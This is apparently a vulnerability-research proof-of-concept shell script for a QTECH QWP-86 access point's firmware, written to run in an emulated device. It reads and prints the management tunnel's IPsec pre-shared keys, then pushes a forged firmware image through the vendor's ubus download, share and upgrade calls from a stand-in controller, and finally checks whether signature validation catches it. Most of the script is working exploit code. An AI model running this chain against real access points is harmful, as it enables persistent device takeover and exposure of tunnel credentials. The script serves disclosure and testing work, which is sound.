#!/bin/sh
# B16-12 (QTECH QWP-86 v1.14.0-e) lab PoC. It runs INSIDE the emulated AP only (QEMU, slirp
# restrict=on, no disks), is started by rc.d at boot and logs to the serial console.
export PATH=/usr/sbin:/usr/bin:/sbin:/bin
exec >/dev/console 2>&1

# wait for uhttpd (S50) and the wimark.firmware2 ubus object (S15)
n=0
while [ $n -lt 100 ]; do
    if netstat -ltn 2>/dev/null | grep -q ':80 ' && ubus -t 2 list 2>/dev/null | grep -q wimark.firmware2; then
        break
    fi
    sleep 2
    n=$((n + 1))
done
sleep 5
echo "==POC BEGIN=="

echo "## 1. emulated device"
ubus -t 4 call system board
echo

echo "## 2. management-tunnel trust anchor as rendered at boot"
echo "-- grep -n PSK /usr/lib/lua/cpeagent/ipsec/ipsec.secrets"
grep -n 'PSK' /usr/lib/lua/cpeagent/ipsec/ipsec.secrets
echo "-- cat /etc/ipsec.secrets"
cat /etc/ipsec.secrets
echo "-- grep -n -E 'auth=|rightid=|right=' /var/run/wtm-ipsec.conf"
grep -n -E 'auth=|rightid=|right=' /var/run/wtm-ipsec.conf
echo "-- logread | grep -E 'Using PSK|loading secrets'"
logread | grep -E 'Using PSK|loading secrets' | tail -n 3
echo

echo "## 3. signature tooling on the device"
echo "-- ls -l /usr/bin/ucert"
ls -l /usr/bin/ucert 2>&1
echo "-- grep -n REQUIRE_IMAGE_SIGNATURE /lib/upgrade/*.sh /sbin/sysupgrade /usr/libexec/validate_firmware_image"
grep -n 'REQUIRE_IMAGE_SIGNATURE' /lib/upgrade/*.sh /sbin/sysupgrade /usr/libexec/validate_firmware_image 2>/dev/null
echo

echo "## 4. control: original vendor image"
cp /lab/www/vendor.bin /tmp/vendor.bin
echo "-- /usr/libexec/validate_firmware_image /tmp/vendor.bin"
/usr/libexec/validate_firmware_image /tmp/vendor.bin
echo "exit=$?"
echo

echo "## 5. controller message -> vendor download path (forged image served by a stand-in controller on 127.0.0.1:8080)"
uhttpd -f -p 127.0.0.1:8080 -h /lab/www &
sleep 3
echo '-- ubus call wimark.firmware2 download {"url":"http://127.0.0.1:8080/poc-forged.bin","available_md5":"00000000000000000000000000000000"}'
ubus -t 4 call wimark.firmware2 download '{"url":"http://127.0.0.1:8080/poc-forged.bin","available_md5":"00000000000000000000000000000000"}'
echo "download exit=$?"
sleep 25
echo "-- ubus call wimark.firmware2 status"
ubus -t 4 call wimark.firmware2 status
echo "-- logread | grep -i selfupgrade2 | tail -n 4"
logread | grep -i 'selfupgrade2' | tail -n 4
ls -l /tmp/fw_selfupgrade.bin
md5sum /tmp/fw_selfupgrade.bin
echo

echo "## 6. share(): pending image linked into the web root"
echo "-- ubus call wimark.firmware2 share"
ubus -t 4 call wimark.firmware2 share
echo "share exit=$?"
ls -l /www/fw_selfupgrade.bin
echo "==POC SHARE READY=="
sleep 30

echo "## 7. device-side validation of the downloaded forged image"
echo "-- /usr/libexec/validate_firmware_image /tmp/fw_selfupgrade.bin"
/usr/libexec/validate_firmware_image /tmp/fw_selfupgrade.bin
echo "exit=$?"
echo "-- sysupgrade --test /tmp/fw_selfupgrade.bin"
sysupgrade --test /tmp/fw_selfupgrade.bin
echo "sysupgrade --test exit=$?"
echo

echo "## 8. what a working check (fwtool.sh:21-22) would say: vendor usign vs. image payload"
for img in /tmp/vendor.bin /tmp/fw_selfupgrade.bin; do
    rm -f /tmp/sysupgrade.ucert /tmp/cert1.sig /tmp/cert2.sig
    fwtool -q -s /tmp/sysupgrade.ucert "$img"
    lua -e 'local f = assert(io.open("/tmp/sysupgrade.ucert", "rb")); local d = f:read("*a"); f:close()
        local i = 0
        for c in d:gmatch("untrusted comment: signed by key [^\n]+\n([^\n]+)\n") do
            i = i + 1
            local o = assert(io.open("/tmp/cert" .. i .. ".sig", "wb"))
            o:write("untrusted comment: signed by key 491b8c6abaa45e5b\n" .. c .. "\n"); o:close()
        end
        print("usign signatures found in trailer: " .. i)'
    fwtool -q -T -s /dev/null "$img" > /tmp/payload.bin
    for s in /tmp/cert1.sig /tmp/cert2.sig; do
        echo "-- usign -V -p /etc/opkg/keys/491b8c6abaa45e5b -x $s -m /tmp/payload.bin   ($img)"
        usign -V -p /etc/opkg/keys/491b8c6abaa45e5b -x "$s" -m /tmp/payload.bin
        echo "usign exit=$?"
    done
done
echo

echo "## 9. upgrade through the vendor entry point, force_upgrade=false"
echo '-- ubus call wimark.firmware2 upgrade {"force_upgrade":false}'
ubus -t 8 call wimark.firmware2 upgrade '{"force_upgrade":false}'
echo "upgrade exit=$?"
echo "==POC END=="
